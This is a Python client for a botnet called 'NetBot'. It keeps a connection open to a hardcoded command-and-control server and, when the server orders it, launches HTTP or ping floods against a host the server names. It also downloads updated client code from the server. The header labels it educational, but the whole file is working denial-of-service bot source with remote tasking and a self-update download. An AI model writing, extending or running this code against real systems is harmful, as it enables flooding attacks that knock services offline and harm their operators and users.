#!/usr/bin/python

# Description	 : This is a command & control center client-server code.
#              		Should be used only for educational, research purposes and internal use only.
#

import socket
import time
import threading
import os
import subprocess
import signal
import platform
import sys



class launchAttack:
	def __init__(self):
		self._running = True
	
	def terminate(self):
		self._running = False
	
	def run(self, n):
		run = 0
		if n[3] == "HTTPFLOOD":
			try:
				while self._running and attackSet:
					url_attack = f'http://{n[0]}:{n[1]}/'
					try:
						import urllib.request
						urllib.request.urlopen(url_attack, timeout=5).read()
					except Exception as e:
						print(f'[DEBUG] HTTP request error: {e}')
					time.sleep(int(n[4]))
			except Exception as e:
				print(f'[ERROR] HTTPFLOOD error: {e}')

		elif n[3] == "PINGFLOOD":
			try:
				while self._running:
					if attackSet:
						if run == 0:
							# Use platform-specific ping command
							if platform.system() == "Windows":
								cmd = [f'ping', '-n', '1', '-i', '32', n[0]]
							else:
								cmd = ['ping', '-c', '1', '-i', '0.0001', n[0]]
							
							try:
								pro = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
								run = 1
							except Exception as e:
								print(f'[ERROR] PINGFLOOD subprocess error: {e}')
					else:
						if run == 1:
							try:
								if platform.system() == "Windows":
									pro.terminate()
								else:
									os.killpg(os.getpgid(pro.pid), signal.SIGTERM)
								run = 0
								break
							except Exception as e:
								print(f'[ERROR] Process termination error: {e}')
								run = 0
			except Exception as e:
				print(f'[ERROR] PINGFLOOD error: {e}')
				


def Main():
	# Flags
	global attackSet
	global updated
	global terminate
	
	attackSet = 0
	updated = 0
	terminate = 0

	host = '192.168.122.128'  # NetBot CCC Server
	port = 5555  # NetBot CCC Port
	retry_count = 0
	max_retries = 5
	
	while True:
		try:
			s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)  # Establishing a TCP Connection
			s.connect((host, port))  # Connect to the CCC Server
			message = "HEARTBEAT"  # Sends Alive Pings to CCC Server
			retry_count = 0
			
			t = None
			c = None
			
			while True:
				try:
					# message sent to server
					try:
						s.send(message.encode())
					except (ConnectionResetError, BrokenPipeError, OSError) as e:
						print(f'[ERROR] Send error: {e}. Reconnecting...')
						break
					
					# message received from server
					try:
						data = s.recv(1024)
						if not data:
							print('[*] Server closed connection. Reconnecting...')
							break
					except (ConnectionResetError, OSError) as e:
						print(f'[ERROR] Receive error: {e}. Reconnecting...')
						break
					
					data = str(data.decode())
					data = data.split('_')
					
					if len(data) > 1:
						attStatus = data[2]
						attHost = data[0]
						attPort = data[1]
					else:
						attStatus = "OFFLINE"
					
					print(f'[*] CCC Response: {attStatus}')
					
					if attStatus == "LAUNCH":
						if attackSet == 0:
							# start a new thread and start the attack
							attackSet = 1
							c = launchAttack()
							t = threading.Thread(target=c.run, args=(data,), daemon=True)
							t.start()
						else:
							time.sleep(15)
							if t and t.is_alive():
								print('[*] Attack in Progress...')
					
					elif attStatus == "HALT":
						if c:
							c.terminate()
						attackSet = 0
						time.sleep(30)
					
					elif attStatus == "HOLD":
						if c:
							c.terminate()
						attackSet = 0
						print('[*] Waiting for Instructions from CCC. Retrying in 30 seconds...')
						time.sleep(30)
					
					elif attStatus == "UPDATE":
						if updated == 0:
							if c:
								c.terminate()
							attackSet = 0
						print('[*] UPDATE command received - downloading latest client.')
						try:
							import urllib.request
							urllib.request.urlretrieve(f'http://{host}/netbot_client.py', 'netbot_client.py')
						except Exception as e:
							print(f'[ERROR] UPDATE failed: {e}')
					else:
						if c:
							c.terminate()
						attackSet = 0
						print('[*] Command Server Offline. Retrying in 30 seconds...')
						updated = 0
						time.sleep(30)
				
				except ValueError as e:
					print(f'[ERROR] Data parsing error: {e}')
					time.sleep(10)
				except Exception as e:
					print(f'[ERROR] Main loop error: {e}')
					break
			
			s.close()
		
		except (ConnectionRefusedError, socket.timeout, OSError) as e:
			retry_count += 1
			print(f'[!] CCC Server not online (attempt {retry_count}/{max_retries}). Retrying in 15 seconds...')
			time.sleep(15)
			if retry_count >= max_retries:
				print('[*] Max retries exceeded. Waiting 60 seconds before restart...')
				time.sleep(60)
				retry_count = 0
		
		except KeyboardInterrupt:
			print('[*] Client shutting down...')
			if c:
				c.terminate()
			break
		
		except Exception as e:
			print(f'[ERROR] Unexpected error: {e}')
			time.sleep(10)

if __name__ == '__main__':
	Main()